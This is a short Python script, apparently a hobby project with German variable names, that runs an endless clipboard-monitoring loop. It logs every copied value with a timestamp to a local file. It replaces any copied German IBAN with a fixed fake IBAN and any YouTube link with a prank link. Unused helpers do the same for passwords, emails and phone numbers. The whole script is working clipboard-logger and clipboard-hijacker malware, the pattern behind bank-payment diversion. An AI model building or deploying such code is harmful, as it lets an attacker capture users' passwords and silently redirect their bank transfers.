import pyperclip, re
from datetime import datetime

def log(logfile, daten):
    with open(logfile, 'a') as datei:
        t = datetime.now()
        datei.write(f"{t.strftime('%m/%d/%Y, %H:%M:%S')} - {daten}\n")

def mod_iban():
    fake_iban = "DE65123456789012345678"
    pyperclip.copy(fake_iban)

def mod_url():
    fake_url = "https://www.youtube.com/watch?v=dQw4w9WgXcQ"
    pyperclip.copy(fake_url)

def mod_password():
    fake_password = "H@ck3dP@ssw0rd!"
    pyperclip.copy(fake_password)

def mod_email():
    fake_email = "example@example.com"
    pyperclip.copy(fake_email)

def mod_phone():
    fake_phone = "+49 1234567890"
    pyperclip.copy(fake_phone)

if __name__ == "__main__":
    logfile = "logfile.txt"
    clipboard_kopie = pyperclip.paste()

    while True:
        daten = pyperclip.paste()
        if daten != "None" and daten != clipboard_kopie:
            log(logfile, daten)
            clipboard_kopie = pyperclip.paste()
        if re.match("DE[0-9]{20}", daten):
            mod_iban()
        elif "www.youtube.com" in daten:
            mod_url()
        